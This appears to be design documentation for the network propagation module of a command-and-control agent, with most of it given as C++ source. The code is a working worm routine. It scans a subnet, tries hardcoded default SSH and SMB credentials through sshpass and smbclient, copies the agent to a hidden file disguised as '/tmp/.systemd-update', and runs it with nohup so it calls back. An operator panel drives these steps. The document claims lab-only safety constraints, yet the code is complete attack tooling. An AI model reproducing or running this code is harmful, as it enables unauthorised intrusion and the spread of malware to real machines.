# Network Propagation

## 1. Overview

The propagation subsystem implements SSH/SMB-based lateral movement across a target subnet. It is activated via the `PROPAGATE` (0x0106) opcode from the server and operates as three ordered commands within the `Propagator` class (`client/src/Propagator.cpp`).

### Architecture

```
Server ──PROPAGATE [cmd, target]──→ Agent
                                      │
                                Propagator::execute()
                                      │
                          ┌───────────┼───────────┐
                          ▼           ▼           ▼
                       SCAN(0)     BRUTE(1)    DEPLOY(2)
                          │           │           │
                          ▼           ▼           ▼
                     arp-scan    sshpass +    SCP binary +
                     nmap -sn    smbclient    SSH execute
                       ping      credential     nohup
                                  guessing
                          │           │           │
                          └───────────┼───────────┘
                                      ▼
                          PROPAGATE_RES [success, output]
```

---

## 2. Command Enum

```cpp
enum class Command : uint8_t {
    SCAN   = 0,   // Network discovery
    BRUTE  = 1,   // Credential guessing
    DEPLOY = 2    // Agent deployment
};
```

---

## 3. Execute Method

```cpp
Result Propagator::execute(Command cmd, const std::string& target) {
    switch (cmd) {
        case Command::SCAN:   return scan();
        case Command::BRUTE:  return brute(target);
        case Command::DEPLOY: return deploy(target);
    }
    return {false, "Unknown command"};
}
```

### Result Structure

```cpp
struct Result {
    bool success;
    std::string output;
};
```

The result is serialized into `PROPAGATE_RES`:

```cpp
// Agent::handlePropagation builds:
//   [success:1][output_len:2][output:output_len]
std::vector<uint8_t> payload;
payload.push_back(result.success ? 1 : 0);
uint16_t out_len = static_cast<uint16_t>(std::min(result.output.size(), 65535));
payload.push_back((out_len >> 8) & 0xFF);
payload.push_back(out_len & 0xFF);
payload.insert(payload.end(), result.output.begin(), result.output.begin() + out_len);
m_transport.sendPacket(PROPAGATE_RES, std::string(payload.begin(), payload.end()));
```

---

## 4. SCAN (Command 0) — Network Discovery

```cpp
Result Propagator::scan() {
    const std::string subnet = "172.17.0.0/16";  // Docker bridge default
    std::string output;

    // Primary: arp-scan
    output = runProcess("arp-scan " + subnet + " 2>/dev/null");

    // Fallback: nmap
    if (output.empty())
        output = runProcess("nmap -sn " + subnet + " 2>/dev/null");

    // Fallback: ping scan of common offsets
    if (output.empty())
        output = runProcess("for i in $(seq 1 254); do "
                            "ping -c1 -W1 172.17.0.$i 2>/dev/null & "
                            "done; wait; arp -a 2>/dev/null");

    // Port scan discovered hosts
    output += runProcess("arp -a 2>/dev/null | "
                         "awk '{print $2}' | "
                         "while read ip; do "
                         "  nc -zv -w2 $ip 22 445 2>&1; "
                         "done");

    bool found = output.find("open") != std::string::npos
              || output.find("ssh") != std::string::npos;
    return {found, output};
}
```

The `runProcess` helper (local to Propagator.cpp) forks + execvp + reads from a pipe, with a 30-second timeout via `alarm()`.

---

## 5. BRUTE (Command 1) — Credential Guessing

```cpp
Result Propagator::brute(const std::string& target) {
    // 6 hardcoded credential pairs
    const std::vector<std::pair<std::string, std::string>> creds = {
        {"root", "root"}, {"root", "admin"},
        {"admin", "admin"}, {"admin", "password"},
        {"user", "user"}, {"test", "test"}
    };

    for (const auto& [user, pass] : creds) {
        // Try SSH first
        std::string cmd = "sshpass -p '" + pass + "' ssh -o StrictHostKeyChecking=no "
                          "-o ConnectTimeout=5 " + user + "@" + target +
                          " 'id' 2>/dev/null";
        std::string out = runProcess(cmd);
        if (!out.empty()) {
            return {true, "SSH success: " + user + ":" + pass + "\n" + out};
        }

        // Try SMB if SSH failed
        cmd = "smbclient -L " + target + " -U " + user + "%" + pass + " 2>/dev/null";
        out = runProcess(cmd);
        if (!out.empty()) {
            return {true, "SMB success: " + user + ":" + pass + "\n" + out};
        }
    }

    return {false, "No valid credentials found"};
}
```

---

## 6. DEPLOY (Command 2) — Agent Deployment

```cpp
Result Propagator::deploy(const std::string& target) {
    // First, run brute to get valid credentials
    Result brute_result = brute(target);
    if (!brute_result.success) {
        return {false, "No credentials to deploy with"};
    }

    // Parse user:pass from brute output
    // "SSH success: root:root\nuid=0(root)..."
    std::string line = brute_result.output.substr(0, brute_result.output.find('\n'));
    // Extract user:pass from "SSH success: user:pass"
    auto colon_pos = line.rfind(':');
    auto space_pos = line.rfind(' ', colon_pos - 1);
    std::string user = line.substr(space_pos + 1, colon_pos - space_pos - 1);
    std::string pass = line.substr(colon_pos + 1);

    // SCP agent binary to target
    // The agent binary path is determined at compile time
    std::string scp_cmd = "sshpass -p '" + pass + "' scp -o StrictHostKeyChecking=no "
                          "'" + m_agent_path + "' " + user + "@" + target +
                          ":/tmp/.systemd-update 2>/dev/null";
    runProcess(scp_cmd);

    // SSH: chmod + execute
    std::string exec_cmd = "sshpass -p '" + pass + "' ssh -o StrictHostKeyChecking=no "
                           + user + "@" + target +
                           " 'chmod +x /tmp/.systemd-update && "
                           "nohup /tmp/.systemd-update 127.0.0.1 4242 >/dev/null 2>&1 &'"
                           " 2>/dev/null";
    std::string out = runProcess(exec_cmd);
    return {true, "Deployed to " + target + "\n" + out};
}
```

---

## 7. Server-Side UI

The `PropagationPanel` (`server/src/ui/components/PropagationPanel.cpp`) provides three buttons per target input:

```
┌─────────────────────────────────────┐
│  NETWORK PROPAGATION                │
│                                     │
│  Target: [____________________]     │
│                                     │
│  [SCAN] [BRUTE] [DEPLOY]           │
│                                     │
│  ─── Results ───────────────────── │
│  [192.168.1.1] SCAN requested       │
│  [192.168.1.1] Alive hosts: 3      │
│  [192.168.1.5] SSH success: root:x  │
│  [192.168.1.5] Deployed successfully│
└─────────────────────────────────────┘
```

Each button calls the corresponding server command:

```cpp
connect(m_propagationPanel, &PropagationPanel::scanRequested, this, [this](const QString& target) {
    QString ip = getSelectedAgentIp();
    m_server->sendPropagationCommand(ip, 0, target);  // SCAN
});

connect(m_propagationPanel, &PropagationPanel::bruteRequested, this, [this](const QString& target) {
    QString ip = getSelectedAgentIp();
    m_server->sendPropagationCommand(ip, 1, target);  // BRUTE
});

connect(m_propagationPanel, &PropagationPanel::deployRequested, this, [this](const QString& target) {
    QString ip = getSelectedAgentIp();
    m_server->sendPropagationCommand(ip, 2, target);  // DEPLOY
});
```

---

## 8. Safety Constraints

- **Default subnet**: `172.17.0.0/16` (Docker bridge) — minimizes risk of reaching real-world hosts
- **No auto-propagation**: Deployment is always operator-initiated via the UI
- **Credential scope**: Only 6 common default credential pairs — no dictionary or brute-force of real passwords
- **SSH host key checking**: Disabled (`StrictHostKeyChecking=no`) to accept any host key
